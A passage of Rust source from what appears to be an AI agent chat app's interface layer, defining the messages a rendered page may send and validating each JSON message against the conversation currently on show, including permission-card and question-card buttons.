    /// Open or close the group whose first row is `id`, as its head's click.
    Group(u64),
    /// Open or close call row `id`, as its click.
    Row(u64),
    /// Piece `n` on the question card, opened beside (`card_shelf`).
    Proof(u32),
    /// Link `n` of reply `id` as drawn at revision `rev`, in the order its markdown listed them
    /// then (`⌘`: as the native ⌘-click). A reply that grows keeps its links: the shell reads
    /// them from that revision's push.
    Link {
        id: u64,
        n: usize,
        rev: u64,
        cmd: bool,
        /// The right button's: its menu.
        menu: bool,
    },
    /// Use `id`, on its row or first on its turn's line, as a click there: shown in the task's audit, beside.
    Step(u64),
    /// The file call `id` names, as its path's click: opened beside.
    CallFile(u64),
    /// The user's last press was in the transcript (⌘A is its), or elsewhere on the page.
    Pressed(bool),
    /// Where the page drew its controls, in points from its top-left: sneak labels and tests'
    /// clicks find them. Each id is one the native drawer gives the same control.
    Controls(Vec<(String, [f32; 4])>),
    /// A press in the draft at UTF-16 `at` (`count` 2: a word, 3: all; `shift` extends).
    Press {
        at: usize,
        count: usize,
        shift: bool,
    },
    /// The pressed pointer moved to UTF-16 `to` in the draft.
    Drag(usize),
    /// Where the page drew the caret, from its top-left, for the draft it last drew; and the
    /// UTF-16 place on the row drawn above and below it (none on the first or last): ↑ and ↓.
    Caret {
        rect: [f32; 4],
        up: Option<usize>,
        down: Option<usize>,
    },
    /// A queued message back in the composer (`edit`), or removed.
    Queue {
        id: u64,
        edit: bool,
    },
    /// The queue's Send now.
    QueueNow,
    /// The brief's readout, a link chip, Copy, ↻; or a suggestion taken (`Act::Take`).
    Brief(crate::summary::Act),
    /// The handoff card's row: open or fold it.
    Handoff,
    /// The handoff card's Continue: the next runner takes the task over.
    HandoffContinue,
    /// The mic, as its press: dictation starts, or keeps the words.
    Mic,
    /// 💬, as its click: comment mode for this conversation.
    Comment,
    /// The model's chip: its picker.
    Model,
    /// The effort's chip: its picker.
    Effort,
    /// A chip of a task not started: its menu.
    StartPick(StartPick),
    /// The permission mode's chip: its picker.
    Mode,
    Start,
    /// The offer line's link: `offer-restart`.
    Offer(&'static str),
    /// A press in the composer: the keyboard to it.
    Keys,
    /// A pasted image's ×.
    ImageRemove(String),
    /// Picture `n` of reply `id` (or image `n` of message `id`), as its click: Quick Look (`⌘`:
    /// beside the conversation).
    Picture {
        id: u64,
        n: usize,
        cmd: bool,
    },
    /// A header button's click, by its native id (`talk-done`, `view-terminal`).
    Head(String),
    /// A button of a waiting draft's, setting's or move's row, as drawn (`MessageRow::asks`).
    RowAsk {
        id: u64,
        act: RowAct,
    },
    /// A control of dispatcher's ask `ask` as drawn (`held`).
    Dispatch {
        ask: u64,
        act: DispatchAct,
    },
    /// A control of Ask's slip of ask `ask`, as drawn (`View::slip`).
    Slip {
        ask: u64,
        act: SlipAct,
    },
    /// The header's pull request clicked: a web pane on it, with `browser` (⌘) the browser.
    Pr {
        browser: bool,
    },
    /// A button of the permission card drawn: the shell sends its action, which
    /// the core refuses if another card is first by then.
    Card {
        card: CardId,
        act: CardAct,
    },
    /// A control of the question card drawn: a row, a tab, Next or Submit, Decline
    /// all. The core refuses it if another card is first by then.
    Question {
        card: CardId,
        act: crate::ask::Act,
    },
    /// Link `n` of question card `card`'s question `tab`, the one on show, in its markdown's order;
    /// `menu`: a right press on it.
    QuestionLink {
        card: CardId,
        tab: usize,
        n: usize,
        cmd: bool,
        menu: bool,
    },
    /// A row of the open model menu, as its click: `RowMenuChoose`.
    Menu(usize),
    /// A row of the composer's `@` dropdown, as its click: `TalkMention`.
    Mention(usize),
    /// The new-task box (`TaskBox`): its closed line's click opens it.
    Open,
    /// Dropdown `mark`'s click: its picker's list.
    More(char),
    /// "…"'s click: the dropdowns its row had no room for.
    Over(Vec<char>),
    /// "?"'s click: the tags' caps show, or go.
    Sheet,
    /// A tag's cap: its mark typed.
    Tag(char),
    /// The Switch of a box that goes to another workspace.
    Switch,
    /// Its *Start on* a machine, while it would wait here.
    There,
    /// Start now: the line's task starts over the limit (`Action::ComposeSubmit`).
    Now,
    /// A chip's ×, by its id.
    Chip(String),
    /// File `file`'s path in call `id`'s diff: revealed, as its click.
    DiffPath {
        id: u64,
        file: usize,
        cmd: bool,
    },
    /// A Copy's click on message or reply `id`, or on call `id`'s input or output, as drawn at
    /// revision `rev`: one changed since copies nothing (a streaming reply grew).
    Copy {
        id: u64,
        of: CopyOf,
        rev: u64,
    },
    /// The transcript has a selection (⌘C copies it), or none.
    Selection(bool),
    /// What the user selected, asked for by ⌘C (`serial`: the shell's ask): part `part` of `of`,
    /// each under `MAX_ASK` (a selection of any size copies whole). `of` 0: more than `MAX_COPY_PARTS`.
    Copied {
        serial: u64,
        part: usize,
        of: usize,
        text: String,
    },
    /// The draft drawn: its echo (`serial`: the push that carried it).
    Drew(u64),
    /// Something on the page moves (a spinner, the shimmer, the caret's blink, a transition), or
    /// nothing does any more: the shell begins its frames at the display's rate meanwhile.
    Moving(bool),
    /// The page changed by itself (its clock ticked): a frame to show it.
    Frame,
    /// The frame times of the last scroll, in ms: how many, p50, p95, the longest.
    Frames {
        n: usize,
        p50: f32,
        p95: f32,
        max: f32,
    },
}

/// Call `id` as drawn: a row of its own, or in an open group.
pub fn shown_call(view: &View, id: u64) -> Option<&CallRow> {
    view.rows.iter().find_map(|row| match row {
        Row::Call(call) if call.id == id => Some(call),
        Row::Group { calls, open: true, .. } => calls.iter().find(|call| call.id == id),
        _ => None,
    })
}

/// Each entry that shows images, by its id, its birth and how many: a message, a look.
fn pictured(view: &View) -> impl Iterator<Item = (u64, u64, usize)> {
    view.rows.iter().flat_map(|row| match row {
        Row::You { id, born, images, .. } => vec![(*id, *born, images.len())],
        Row::Uses { looks, .. } => looks.iter().map(|look| (look.id, look.born, 1)).collect(),
        _ => Vec::new(),
    })
}

/// Call `id`'s input (else its output) drawn: open, and it has it.
fn part_shown(view: &View, id: u64, input: bool) -> bool {
    shown_call(view, id)
        .is_some_and(|call| call.open && if input { call.input.is_some() } else { call.output.is_some() })
}

/// What a Copy copies: a message as plain text or as written, a reply's `n`th code block (in
/// the order its markdown lists them), a call's input or output as drawn.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum CopyOf {
    Plain,
    Markdown,
    Code(usize),
    Input,
    Output,
}

/// A permission card's button (its key's): Allow (`a`), Deny (`d`), Show all (`s`), Deny with a
/// message (`m`), and the message's ↵.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum CardAct {
    Allow,
    Deny,
    All,
    Note,
    Send,
}

/// What an ask may do, and so which page is heard for it: every page tells its own reports; a
/// page not the shown conversation's (a kept pane's) also changes how it reads; only the shown
/// one's acts.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Reach {
    /// The page's own report (loaded, where it drew, its paints, a selection, a copy's part).
    Told,
    /// Changes only how the conversation reads (a group opened, a link or picture followed).
    Read,
    /// The user's act on the conversation (the composer, the queue, the header's buttons).
    Act,
}

impl Ask {
    /// Its reach (`Reach`). Every ask is named: a new one is placed here.
    pub fn reach(&self) -> Reach {
        match self {
            Ask::Ready
            | Ask::Controls(_)
            | Ask::Caret { .. }
            | Ask::Selection(_)
            | Ask::Pressed(_)
            | Ask::Copied { .. }
            | Ask::Drew(_)
            | Ask::Moving(_)
            | Ask::Frame
            | Ask::Frames { .. } => Reach::Told,
            Ask::Group(_)
            | Ask::Row(_)
            | Ask::Proof(_)
            | Ask::Link { .. }
            | Ask::QuestionLink { .. }
            | Ask::CallFile(_)
            | Ask::Step(_)
            | Ask::Picture { .. }
            | Ask::DiffPath { .. }
            | Ask::Copy { .. } => Reach::Read,
            Ask::Press { .. }
            | Ask::Drag(_)
            | Ask::Queue { .. }
            | Ask::QueueNow
            | Ask::Brief(_)
            | Ask::Handoff
            | Ask::HandoffContinue
            | Ask::Mic
            | Ask::Comment
            | Ask::Model
            | Ask::Effort
            | Ask::StartPick(_)
            | Ask::Mode
            | Ask::Start
            | Ask::Offer(_)
            | Ask::Keys
            | Ask::ImageRemove(_)
            | Ask::Head(_)
            | Ask::RowAsk { .. }
            | Ask::Dispatch { .. }
            | Ask::Slip { .. }
            | Ask::Pr { .. }
            | Ask::Card { .. }
            | Ask::Question { .. }
            | Ask::Menu(_)
            | Ask::Mention(_)
            | Ask::Open
            | Ask::More(_)
            | Ask::Over(_)
            | Ask::Sheet
            | Ask::Tag(_)
            | Ask::Switch
            | Ask::There
            | Ask::Now
            | Ask::Chip(_) => Reach::Act,
        }
    }
}

/// `message` from the page, read against what it shows (`view`) and its conversation's key
/// (`talk::key`). Refused: anything but the closed set, or about a row not on show.
pub fn ask(message: &str, view: &View, key: &str) -> Result<Ask, String> {
    if message.len() > MAX_ASK {
        return Err("too long".into());
    }
    let value: Value = serde_json::from_str(message).map_err(|_| "not JSON".to_string())?;
    // A click on another conversation's page, heard after the switch: its ids are not this one's.
    if value["t"] != "ready" && value["key"].as_str() != Some(key) {
        return Err("another conversation's".into());
    }
    let id = || value["id"].as_u64().ok_or_else(|| "no id".to_string());
    // The card the page drew: its agent and run too, as two agents' tickets may be the same number.
    let names = |card: CardId| {
        let at = (value["run"].as_u64(), value["ticket"].as_u64()) == (Some(card.run), Some(card.ticket));
        at && serde_json::to_value(card.of).is_ok_and(|by| value["by"] == by)
    };
    // Each clickable row by id, with its revision.
    let groups = || {
        view.rows.iter().filter_map(|row| match row {
            Row::Group { id, born, .. } => Some((*id, *born)),
            // One that holds words for Send never folds.
            Row::Board { id, board, .. } if board.held.is_none() => Some((*id, 0)),
            _ => None,
        })
    };
    let activities = || {
        view.rows.iter().filter_map(|row| match row {
            Row::Activity { id, born, .. } => Some((*id, *born)),
            _ => None,
        })
    };
    // A closed group's rows are in the view, not on show. A message that leads somewhere is one too.
    let calls = || {
        view.rows.iter().flat_map(|row| match row {
            Row::Message(message) if message.goes => vec![(message.id, message.born)],
            Row::Call(call) => vec![(call.id, call.born)],
            Row::Group { calls, open: true, .. } => calls.iter().map(|call| (call.id, call.born)).collect(),
            _ => Vec::new(),
        })
    };
    // The `task_evidence` calls drawn as their proof.
    let proofs = || {
        view.rows.iter().flat_map(|row| match row {
            Row::Call(call) => call.proof.iter().map(|_| call.id).collect(),
            Row::Group { calls, open: true, .. } => {
                calls.iter().filter(|call| call.proof.is_some()).map(|call| call.id).collect()
            }
            _ => Vec::new(),
        })
    };
    let yours = || {
        view.rows.iter().filter_map(|row| match row {
            Row::You { id, born, .. } => Some((*id, *born)),
            _ => None,
        })
    };
    let says = || {
        view.rows.iter().filter_map(|row| match row {
            Row::Say { id, born, .. } => Some((*id, *born)),
            // Its posts' links.
            Row::Board { id, .. } => Some((*id, 0)),
            _ => None,
        })
    };
    // A use whose click shows it in the task's audit.
    let step = |of: u64| {
        view.rows.iter().any(|row| match row {
            Row::Uses { steps, .. } => steps.iter().any(|(.., opens)| *opens == Some(of)),
            Row::Acted { opens, .. } => *opens == of,
            _ => false,
        })
    };
    // The row `id` among `rows` (each with when it was added), the entry the page drew: not one
    // added since under its id (a watched file read anew). One that only changed is the same.
    let drawn = |rows: Vec<(u64, u64)>, id: u64| -> Result<(), String> {
        let seen = value["rev"].as_u64().ok_or("no revision")?;
        let (_, rev) = rows.into_iter().find(|(of, _)| *of == id).ok_or("not on show")?;
        if rev > seen { Err("another entry since it was drawn".into()) } else { Ok(()) }
    };
    match value["t"].as_str() {
        Some("ready") => Ok(Ask::Ready),
        Some("group") => {
            let id = id()?;
            drawn(groups().chain(activities()).collect(), id).map(|()| Ask::Group(id))
        }
        Some("row") => {
            let id = id()?;
            drawn(calls().collect(), id).map(|()| Ask::Row(id))
        }
        Some("link") => {
            let id = id()?;
            let n = value["n"].as_u64().ok_or("no link")? as usize;
            let rev = value["rev"].as_u64().unwrap_or_default();
            let (cmd, menu) = (value["cmd"] == true, value["menu"] == true);
            drawn(says().collect(), id).map(|()| Ask::Link { id, n, rev, cmd, menu })
        }
        Some("call_file") => {
            let id = id()?;
            drawn(calls().collect(), id)?;
            filed(view, id).then_some(Ask::CallFile(id)).ok_or_else(|| "no file".into())
        }
        Some("step") => id().and_then(|id| step(id).then_some(Ask::Step(id)).ok_or_else(|| "no such step".into())),
        Some("pressed") => Ok(Ask::Pressed(value["in"] == true)),
        Some("press" | "drag") => {
            let draft = view.foot.as_ref().and_then(|foot| foot.draft.as_ref()).ok_or("no draft")?;
            let len = draft.text.encode_utf16().count();
            let at = value["at"].as_u64().filter(|at| *at as usize <= len).ok_or("not in the draft")? as usize;
            Ok(match value["t"].as_str() {
                Some("press") => {
                    let count = value["count"].as_u64().unwrap_or(1).clamp(1, 3) as usize;
                    Ask::Press { at, count, shift: value["shift"] == true }
                }
                _ => Ask::Drag(at),
            })
        }
        Some("caret") => {
            let draft = view.foot.as_ref().and_then(|foot| foot.draft.as_ref()).ok_or("no draft")?;
            let len = draft.text.encode_utf16().count() as u64;
            let rect = rect_of(&value["rect"])?;
            let place = |key: &str| value[key].as_u64().filter(|at| *at <= len).map(|at| at as usize);
            Ok(Ask::Caret { rect, up: place("up"), down: place("down") })
        }
        Some("queue") => {
            let id = id()?;
            let queue = view.foot.as_ref().and_then(|foot| foot.queue.as_ref()).ok_or("no queue")?;
            let on = queue.rows.iter().any(|row| row.id == id);
            on.then_some(Ask::Queue { id, edit: value["edit"] == true }).ok_or_else(|| "no such queued".into())
        }
        Some("queue_now") => {
            let sends = view.foot.as_ref().and_then(|foot| foot.queue.as_ref()).is_some_and(|q| q.now.is_some());
            sends.then_some(Ask::QueueNow).ok_or_else(|| "no Send now".into())
        }
        Some("handoff") => {
            let foot = view.foot.as_ref().ok_or("no composer")?;
            foot.handoff.as_ref().map(|_| Ask::Handoff).ok_or_else(|| "no handoff".into())
        }
        Some("handoff_continue") => {
            let foot = view.foot.as_ref().ok_or("no composer")?;
            let offered = foot.handoff.as_ref().is_some_and(|card| card.open && card.next.is_some());
            offered.then_some(Ask::HandoffContinue).ok_or_else(|| "no Continue".into())
        }
        // A piece on the question card: opened beside, as a proof row's.
        Some("card_proof") => {
            let n = value["n"].as_u64().and_then(|n| u32::try_from(n).ok()).ok_or("no piece")?;
            card_opens(view, n).then_some(Ask::Proof(n)).ok_or_else(|| "not on the card".into())
        }
        Some("brief") => {
            use crate::summary::Act;
            let foot = view.foot.as_ref().ok_or("no composer")?;
            let brief = foot.brief.as_ref();
            let state = brief.map(|brief| brief.state);
            let n = value["n"].as_u64().map(|n| n as usize);
            // A piece's number, never wrapped: 4294967297 is no piece 1.
            let piece = value["n"].as_u64().and_then(|n| u32::try_from(n).ok());
            let act = match value["do"].as_str() {
                Some("toggle") if matches!(state, Some(BriefState::Ready | BriefState::Stale)) => Act::Toggle,
                Some("refresh") if matches!(state, Some(BriefState::Ready | BriefState::Failed)) => Act::Refresh,
                Some("copy") if brief.is_some_and(|brief| brief.open && brief.state == BriefState::Ready) => Act::Copy,
                Some("open")
                    if brief.is_some_and(|b| b.open && n.is_some_and(|n| b.links.get(n).is_some_and(|l| l.linked))) =>
                {
                    Act::Open { n: n.unwrap_or_default(), browser: value["cmd"] == true }
                }
                Some("take") if n.is_none() && foot.ghost => Act::Take(None),
                Some("take") if n.is_some_and(|n| n < foot.chips.len()) => Act::Take(n),
                Some("proof") if piece.is_some_and(|n| brief.is_some_and(|b| b.opens(n))) => {
                    Act::Proof(piece.unwrap_or_default())
                }
                Some("old-proof") if brief.is_some_and(Brief::folds_old) => Act::OldProof,
                _ => return Err("not the brief's".into()),
            };
            Ok(Ask::Brief(act))
        }
        Some("offer") if value["do"] == "wake" => match view.working.as_ref().is_some_and(|w| w.wakes.is_some()) {
            true => Ok(Ask::Offer("offer-wake")),
            false => Err("not asleep".into()),
        },
        Some("offer") => {
            let offer = view.foot.as_ref().and_then(|foot| foot.offer).ok_or("no offer")?;
            match value["do"].as_str() {
                Some("restart") if offer.restart => Ok(Ask::Offer("offer-restart")),
                Some("resume") if offer.resume.is_some() => Ok(Ask::Offer("offer-resume")),
                Some("resume-cancel") if offer.resuming.is_some() => Ok(Ask::Offer("offer-resume-cancel")),
                _ => Err("not the offer's".into()),
            }
        }
        Some(kind @ ("mic" | "comment" | "model" | "effort" | "mode" | "start" | "keys")) => {
            let foot = view.foot.as_ref().ok_or("no composer")?;
            let shown = match kind {
                "mic" => foot.mic.is_some(),
                "comment" => foot.comment,
                "model" => foot.switch,
                "effort" => foot.effort.is_some(),
                "mode" => foot.mode_switch,
                "start" => foot.start.is_some(),
                _ => foot.draft.is_some(),
            };
            if !shown {
                return Err(format!("no {kind} on show"));
            }
            Ok(match kind {
                "mic" => Ask::Mic,
                "comment" => Ask::Comment,
                "model" => Ask::Model,
                "effort" => Ask::Effort,
                "mode" => Ask::Mode,
                "start" => Ask::Start,
                _ => Ask::Keys,
            })
        }
        Some(kind) if let Some(pick) = StartPick::ALL.into_iter().find(|pick| pick.control() == kind) => {
            let shown = view.foot.as_ref().is_some_and(|foot| foot.picks.iter().any(|chip| chip.id == kind));
            if shown { Ok(Ask::StartPick(pick)) } else { Err(format!("no {kind} on show")) }
        }
        Some(kind @ ("open" | "more" | "over" | "sheet" | "tag" | "switch" | "there" | "now" | "chip")) => {
            let foot = view.foot.as_ref().ok_or("no new-task box")?;
            box_ask(kind, &value, foot, foot.task.as_ref().ok_or("no new-task box")?)
        }
        Some("menu") => {
            let menu = view.menu.as_ref().ok_or("no menu")?;
            let n = value["n"].as_u64().map(|n| n as usize).filter(|n| *n < menu.rows.len());
            Ok(Ask::Menu(n.ok_or("not a row on show")?))
        }
        Some("mention") => {
            let menu = view.foot.as_ref().and_then(|foot| foot.mention.as_ref()).ok_or("no @ list")?;
            let n = value["n"].as_u64().map(|n| n as usize).filter(|n| *n < menu.rows.len());
            Ok(Ask::Mention(n.ok_or("not a row on show")?))
        }
        Some("ask_link") => {
            let ask = view.ask.as_ref().filter(|ask| !ask.review).ok_or("no question")?;
            let n = value["n"].as_u64().ok_or("no link")? as usize;
            if !names(ask.id()) || value["tab"].as_u64() != Some(ask.tab as u64) {
                return Err("not the question on show".into());
            }
            let (cmd, menu) = (value["cmd"] == true, value["menu"] == true);
            Ok(Ask::QuestionLink { card: ask.id(), tab: ask.tab, n, cmd, menu })
        }
        Some("ask") => {
            let ask = view.ask.as_ref().ok_or("no question")?;
            if !names(ask.id()) {
                return Err("not the card on show".into());
            }
            let n = |key: &str| value[key].as_u64().map(|n| n as usize).ok_or("no number");
            // Only what the card shows: a row of the tab on show, a tab, its two buttons. Not
            // "Other…" again while its words are typed: a click in them would un-pick it.
            let typing = |row: usize| row + 1 == ask.rows.len() && ask.cursor == row && !ask.review;
            let act = match value["do"].as_str() {
                Some("row") if n("tab")? == ask.tab && n("row")? < ask.rows.len() && !typing(n("row")?) => {
                    crate::ask::Act::Row { question: ask.tab, row: n("row")? }
                }
                Some("tab") if n("tab")? <= ask.tabs.len() && !ask.tabs.is_empty() => {
                    crate::ask::Act::Show { tab: n("tab")? }
                }
                // The tab it was drawn on: a second click of Next must not send from Review.
                Some("submit") if n("tab")? == ask.tab => crate::ask::Act::Submit,
                Some("decline") => crate::ask::Act::Decline,
                _ => return Err("not a control on show".into()),
            };
            Ok(Ask::Question { card: ask.id(), act })
        }
        Some("card") => {
            let card = view.card.as_ref().ok_or("no card")?;
            if !names(card.id()) {
                return Err("not the card on show".into());
            }
            // Only a button the card shows: Allow once allowable, Show all while cut, ↵ while writing.
            let act = match value["do"].as_str() {
                Some("allow") if card.allowable => CardAct::Allow,
                Some("deny") => CardAct::Deny,
                Some("all") if card.cut.is_some() => CardAct::All,
                Some("note") if card.can_note && card.note.is_none() => CardAct::Note,
                Some("send") if card.note.is_some() => CardAct::Send,
                _ => return Err("not a button on show".into()),
            };
            Ok(Ask::Card { card: card.id(), act })
        }
        Some("head") => {
            let name = value["id"].as_str().ok_or("no control")?;
            let head = view.head.as_ref().ok_or("no header")?;
            // Collapsed, only its ⌄, Snooze, Cancel, Done and ⋯ show; Terminal greyed (`view` false) is not pressed.
            let pressable = !matches!(name, "head" | "matrix" | "strip" | "spent")
                && (!head.collapsed
                    || matches!(name, "dial" | "talk-snooze" | "talk-cancel" | "talk-done" | "talk-more")
                    || name.starts_with("lane:"))
                && !(name == "view-terminal" && head.view == Some(false));
            // A face or list row names its sub-agent too: one that moved since it was drawn is refused.
            let face = head_face(head, name);
            let moved = face.is_some_and(|face| value["face"].as_str() != Some(face.id.as_str()));
            (pressable && !moved && head_control(head, name))
                .then(|| match name {
                    "talk-pr" => Ask::Pr { browser: value["cmd"] == true },
                    _ => Ask::Head(name.to_string()),
                })
                .ok_or_else(|| "not a header control on show".into())
        }
        Some("row-ask") => {
            let id = id()?;
            let act = value["of"].as_str().zip(value["do"].as_str()).and_then(|(of, act)| row_act(view, of, id, act));
            act.map(|act| Ask::RowAsk { id, act }).ok_or_else(|| "not a waiting row's button on show".into())
        }
        Some("dispatch") => {
            let ask = id()?;
            let act = value["do"].as_str().and_then(|act| dispatch_act(view, Some(ask), act));
            act.map(|act| Ask::Dispatch { ask, act }).ok_or_else(|| "not a dispatcher control on show".into())
        }
        Some("slip") => {
            let ask = id()?;
            let act = value["do"].as_str().and_then(|act| slip_act(view, Some(ask), act));
            act.map(|act| Ask::Slip { ask, act }).ok_or_else(|| "not a slip control on show".into())
        }
        Some("image_remove") => {
            let name = value["image"].as_str().ok_or("no image")?;
            let on = view.foot.as_ref().is_some_and(|foot| foot.images.iter().any(|image| image == name));
            on.then(|| Ask::ImageRemove(name.to_string())).ok_or_else(|| "no such image".into())
        }
        Some("picture") => {
            let id = id()?;
            let n = value["n"].as_u64().ok_or("no picture")? as usize;
            // A reply's picture, one of a message's images, or a look's.
            let held = pictured(view).filter(|(_, _, len)| n < *len).map(|(id, born, _)| (id, born));
            drawn(says().chain(held).collect(), id).map(|()| Ask::Picture { id, n, cmd: value["cmd"] == true })
        }
        Some("diff_path") => {
            let id = id()?;
            let file = value["file"].as_u64().ok_or("no file")? as usize;
            let rows = view.rows.iter().flat_map(|row| match row {
                Row::Call(call) => vec![call],
                Row::Group { calls, open: true, .. } => calls.iter().collect(),
                _ => Vec::new(),
            });
            drawn(calls().collect(), id)?;
            let mut calls = rows.filter(|call| call.id == id);
            let linked =
                calls.any(|call| call.diff.as_ref().is_some_and(|d| d.files.get(file).is_some_and(|f| f.linked)));
            linked.then_some(Ask::DiffPath { id, file, cmd: value["cmd"] == true }).ok_or_else(|| "no such path".into())
        }
        Some("copy") => {
            let id = id()?;
            let of = match (value["of"].as_str(), value["n"].as_u64()) {
                (Some("plain"), _) => CopyOf::Plain,
                (Some("md"), _) => CopyOf::Markdown,
                (Some("code"), Some(n)) => CopyOf::Code(n as usize),
                (Some("in"), _) => CopyOf::Input,
                (Some("out"), _) => CopyOf::Output,
                _ => return Err("not a copy".into()),
            };
            match of {
                CopyOf::Plain | CopyOf::Markdown => drawn(says().chain(yours()).collect(), id)?,
                CopyOf::Code(_) => drawn(says().collect(), id)?,
                CopyOf::Input | CopyOf::Output => {
                    drawn(calls().collect(), id)?;
                    if !part_shown(view, id, of == CopyOf::Input) {
                        return Err("not open".into());
                    }
                }
            }
            Ok(Ask::Copy { id, of, rev: value["rev"].as_u64().unwrap_or_default() })
        }
        Some("selection") => Ok(Ask::Selection(value["has"] == true)),
        Some("copied") => {
            let serial = value["serial"].as_u64().ok_or("no serial")?;
            let text = value["text"].as_str().ok_or("no text")?;
            let part = value["part"].as_u64().ok_or("no part")? as usize;
            let of = value["of"].as_u64().ok_or("no part count")? as usize;
            if of > MAX_COPY_PARTS || (of > 0 && part >= of) {
                return Err("no such part".into());
            }
            Ok(Ask::Copied { serial, part, of, text: text.to_string() })
        }
        Some("drew") => Ok(Ask::Drew(value["serial"].as_u64().ok_or("no serial")?)),
        Some("moving") => Ok(Ask::Moving(value["on"] == true)),
        Some("frame") => Ok(Ask::Frame),
        Some("frames") => {
            let f = |key: &str| value[key].as_f64().filter(|v| v.is_finite() && *v >= 0.).map(|v| v as f32);
            let n = value["n"].as_u64().ok_or("no count")? as usize;
            match (f("p50"), f("p95"), f("max")) {
                (Some(p50), Some(p95), Some(max)) => Ok(Ask::Frames { n, p50, p95, max }),
                _ => Err("not frame times".into()),
            }
        }
        Some("controls") => {
            let rects = value["rects"].as_array().ok_or("no rects")?;
            if rects.len() > MAX_RECTS {
                return Err("too many rects".into());
            }
            let foot = view.foot.as_ref();
            let head = view.head.as_ref();
            let known = |name: &str| {
                // The open menu's box, or the @ list's: a native part it reaches makes room.
                if name == "talk:menu" {
                    return (view.menu.is_some() || foot.is_some_and(|foot| foot.mention.is_some())).then_some(());
                }
                if let Some(talk) = name.strip_prefix("talk:") {
                    let wakes = talk == "offer-wake" && view.working.as_ref().is_some_and(|w| w.wakes.is_some());
                    let footed = wakes || foot.is_some_and(|foot| foot_control(foot, talk));
                    let headed = head.is_some_and(|head| head_control(head, talk));
                    let carded = view.card.as_ref().is_some_and(|card| card_control(card, talk))
                        || view.ask.as_ref().is_some_and(|ask| ask_control(ask, talk));
                    return (footed || headed || carded).then_some(());
                }
                // The model menu's rows, as the native menu's (`row-menu:N`): a press there is its.
                if let Some(n) = name.strip_prefix("row-menu:") {
                    let n: usize = n.parse().ok()?;
                    return view.menu.as_ref().filter(|menu| n < menu.rows.len()).map(|_| ());
                }
                if name == "dictate-mic" {
                    return foot.and_then(|foot| foot.mic).map(|_| ());
                }
                // An image chip's ×, by its place, as the native one's (`image_chips`).
                if let Some(n) = name.strip_prefix("talk-image:") {
                    let n: usize = n.parse().ok()?;
                    return foot.filter(|foot| n < foot.images.len()).map(|_| ());
                }
                if let Some((foot, task)) = foot.and_then(|foot| Some((foot, foot.task.as_ref()?))) {
                    return box_control(foot, task, name).then_some(());
                }
                // A message's image, by its row and place: `chat-image:<key>:<id>:<n>`.
                if let Some(rest) = name.strip_prefix("chat-image:") {
                    let (id, n) = rest.strip_prefix(key)?.strip_prefix(':')?.split_once(':')?;
                    let (id, n): (u64, usize) = (id.parse().ok()?, n.parse().ok()?);
                    return pictured(view).any(|(of, _, len)| of == id && n < len).then_some(());
                }
                // A code block's Copy, by its reply and place: `chat-code-copy:<key>:<id>:<n>`; a
                // picture alike, `chat-picture:…`; a
                // call's input or output's: `chat-io-copy:<key>:<id>:in|out`.
                let place = |rest: &str| -> Option<(u64, String)> {
                    let (id, last) = rest.strip_prefix(key)?.strip_prefix(':')?.split_once(':')?;
                    Some((id.parse().ok()?, last.to_string()))
                };
                if let Some(rest) = name.strip_prefix("chat-code-copy:").or_else(|| name.strip_prefix("chat-picture:"))
                {
                    let (id, n) = place(rest)?;
                    return (n.parse::<usize>().is_ok() && says().any(|(of, _)| of == id)).then_some(());
                }
                // Ask's slip: its card, its lines, its controls (`ask-slip:send|drop|close`).
                if name == "ask-slip" {
                    return view.slip.as_ref().map(|_| ());
                }
                if let Some(rest) = name.strip_prefix("ask-slip:") {
                    let slip = view.slip.as_ref()?;
                    return (slip_part(slip, rest) || slip_act(view, None, rest).is_some()).then_some(());
                }
                // The dock of what waits for the user, and its buttons.
                if let Some(rest) = name.strip_prefix("chat-asks:") {
                    return (rest == key && !view.asks.is_empty()).then_some(());
                }
                // A waiting row's buttons: `chat-draft:<key>:<draft>:send|copy|decline`, `chat-setting:…:set|keep`, `chat-move:…:move|stay`, `chat-todo:…:add|skip`.
                let asks = ["draft", "setting", "move", "todo", "note"].into_iter();
                let asks =
                    asks.filter_map(|of| Some((of, name.strip_prefix("chat-")?.strip_prefix(of)?.strip_prefix(':')?)));
                if let Some((of, rest)) = asks.last() {
                    let act = rest.strip_prefix(key).and_then(|rest| rest.strip_prefix(':'));
                    let act = act.and_then(|rest| rest.split_once(':'));
                    let (id, act) = act?;
                    return row_act(view, of, id.parse().ok()?, act).map(|_| ());
                }
                // A dispatcher's ask's controls: `chat-dispatch:<key>:send|drop`, as it draws them.
                if let Some(rest) = name.strip_prefix("chat-dispatch:") {
                    let act = rest.strip_prefix(key)?.strip_prefix(':')?;
                    return dispatch_act(view, None, act).map(|_| ());
                }
                // A block's line: `chat-line:<key>:<id>:<n>`, `:raw` its exact text.
                if let Some(rest) = name.strip_prefix("chat-line:") {
                    let (id, n) = place(rest)?;
                    let lines = view.rows.iter().find_map(|row| match row {
                        Row::Board { id: of, board, .. } if *of == id => Some(&board.lines),
                        _ => None,
                    });
                    return line_part(lines?, &n).then_some(());
                }
                if let Some(rest) = name.strip_prefix("chat-io-copy:") {
                    let (id, part) = place(rest)?;
                    return (matches!(part.as_str(), "in" | "out") && part_shown(view, id, part == "in")).then_some(());
                }
                let (kind, rest) = name.split_once(':')?;
                let n: u64 = rest.strip_prefix(key)?.strip_prefix(':')?.parse().ok()?;
                match kind {
                    "chat-copy" | "chat-copy-md" => says().chain(yours()).any(|(s, _)| s == n).then_some(()),
                    "chat-group" => groups().any(|(g, _)| g == n).then_some(()),
                    "chat-activity" => activities().any(|(a, _)| a == n).then_some(()),
                    "chat-row" => calls().any(|(c, _)| c == n).then_some(()),
                    "chat-file" => filed(view, n).then_some(()),
                    "chat-step" | "chat-acted" => step(n).then_some(()),
                    "chat-proof" => proofs().any(|c| c == n).then_some(()),
                    "chat-message" => {
                        view.rows.iter().any(|row| matches!(row, Row::Message(m) if m.id == n)).then_some(())
                    }
                    _ => None,
                }
            };
            let (mut out, mut unknown) = (Vec::new(), None);
            for rect in rects {
                let name = rect[0].as_str().ok_or("no control id")?;
                let at: Vec<Value> = (1..5).map(|i| rect[i].clone()).collect();
                let at = rect_of(&Value::Array(at))?;
                // One not on show is left out alone: the rest keep their places (the model menu's rows).
                match known(name) {
                    Some(()) => out.push((name.to_string(), at)),
                    None => unknown = Some(name),
                }
            }
            if let Some(name) = unknown.filter(|_| out.is_empty()) {
                return Err(format!("not a control on show: {name}"));
            }
